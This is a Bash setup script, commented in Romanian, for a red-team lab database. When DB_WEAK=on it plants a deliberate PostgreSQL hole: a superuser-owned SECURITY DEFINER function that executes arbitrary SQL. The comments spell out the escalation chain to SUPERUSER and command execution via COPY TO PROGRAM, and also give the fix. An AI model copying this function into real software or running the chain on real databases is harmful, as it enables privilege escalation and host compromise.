#!/bin/bash
# ============================================================================
#  VERIGA SLABA INTENTIONATA pentru scenariul de atac (DE DOCUMENTAT IN L1!).
#  Se activeaza DOAR daca pornesti containerul cu  -e DB_WEAK=on .
#  Fara aceasta variabila, baza de date ramane complet securizata.
#
#  Vulnerabilitate: o functie SECURITY DEFINER detinuta de superuserul
#  'postgres' care executa SQL dinamic primit ca argument. Orice rol care o
#  poate apela (aici 'app') ruleaza SQL arbitrar cu drepturile proprietarului.
#  Este un antipattern real: functiile SECURITY DEFINER nu trebuie sa execute
#  SQL dinamic si trebuie sa aiba search_path fixat.
#
#  Lant de atac (red team), dupa ce a devenit root pe 'web' si a citit parola
#  lui 'app' din /etc/app/config.php:
#    psql -h 10.20.20.20 -U app appdb
#    SELECT admin_report('ALTER ROLE app SUPERUSER');   -- ruleaza ca postgres
#    \c                                                 -- reconectare
#    COPY (SELECT 1) TO PROGRAM 'id';                   -- executie de comenzi pe db
#
#  Remediere (de aratat la retestare): stergerea functiei, sau rescrierea ei
#  fara SQL dinamic si cu  SET search_path = public, pg_temp .
# ============================================================================
set -euo pipefail

if [ "${DB_WEAK:-off}" != "on" ]; then
    echo "05-weak.sh: DB_WEAK != on -> baza ramane securizata, nu creez veriga slaba."
    exit 0
fi

echo "05-weak.sh: !!! ATENTIE: creez veriga slaba intentionata (DB_WEAK=on) !!!"

psql -v ON_ERROR_STOP=1 --username "$POSTGRES_USER" --dbname appdb <<'EOSQL'
CREATE OR REPLACE FUNCTION admin_report(p_query text)
RETURNS void
LANGUAGE plpgsql
SECURITY DEFINER           -- ruleaza cu drepturile proprietarului (postgres)
AS $$
BEGIN
    EXECUTE p_query;       -- <-- gaura: executa orice SQL primit
END;
$$;

GRANT EXECUTE ON FUNCTION admin_report(text) TO app;
EOSQL

echo "05-weak.sh: veriga slaba creata."
